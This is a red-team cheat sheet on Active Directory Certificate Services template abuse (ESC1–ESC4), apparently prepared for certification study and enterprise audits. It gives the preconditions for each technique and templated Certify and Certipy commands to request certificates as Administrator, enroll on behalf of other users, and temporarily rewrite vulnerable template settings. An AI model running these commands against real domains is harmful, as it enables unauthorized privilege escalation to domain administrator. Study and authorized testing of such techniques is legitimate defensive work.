# ESC1–ESC4 (Template Abuse)

Certificate template misconfigurations are the most common AD CS findings in CRTP and enterprise audits.

---

## ESC1 — Enrollee Supplies Subject (SAN Control)

### Conditions (all 4 required)
1. Client Authentication EKU enabled.
2. `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` enabled (requester specifies SAN).
3. Manager approval disabled (and no authorized signatures required).
4. Low-privileged user/group holds `Enroll` rights.

{% tabs %}
{% tab title="Windows (Certify)" %}
```cmd
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TEMPLATE_NAME> /altname:Administrator@<DOMAIN>
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<TEMPLATE_NAME>' -upn Administrator@<DOMAIN>
```
{% endtab %}
{% endtabs %}

---

## ESC2 — Any Purpose EKU

Templates with the **Any Purpose** EKU (`2.5.29.37.0`) or no EKU can be used for any purpose, including as an Enrollment Agent (similar to ESC3) if low-privileged enrollment is allowed.

---

## ESC3 — Enrollment Agent Abuse

Templates granting **Certificate Request Agent** EKU allow enrolling on behalf of another user (`onbehalfof`).

{% tabs %}
{% tab title="Windows (Certify)" %}
```cmd
# 1. Request Enrollment Agent certificate
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<AGENT_TEMPLATE>

# 2. Request target cert on behalf of Administrator
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TARGET_TEMPLATE> \
  /onbehalfof:<DOMAIN_SHORT>\Administrator /enrollcert:<AGENT_CERT.pfx> /enrollcertpw:<PFX_PASS>
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
# 1. Request agent cert
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -template '<AGENT_TEMPLATE>'

# 2. Enroll on behalf of Administrator
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<TARGET_TEMPLATE>' -on-behalf-of '<DOMAIN_SHORT>\Administrator' -pfx '<AGENT_CERT.pfx>'
```
{% endtab %}
{% endtabs %}

---

## ESC4 — Vulnerable Template ACL

Holding `GenericAll`, `WriteDacl`, `WriteOwner`, or `WriteProperty` over a certificate template allows temporarily rewriting its configuration to match **ESC1**, issuing a certificate, and restoring the original template settings.

```bash
# Certipy backs up original template config & saves a restore file automatically
certipy template -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -template '<TEMPLATE_NAME>' -save-old
# ...request ESC1 cert with certipy req...
# Restore original template configuration
certipy template -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -template '<TEMPLATE_NAME>' -configuration '<TEMPLATE_NAME>.json'
```

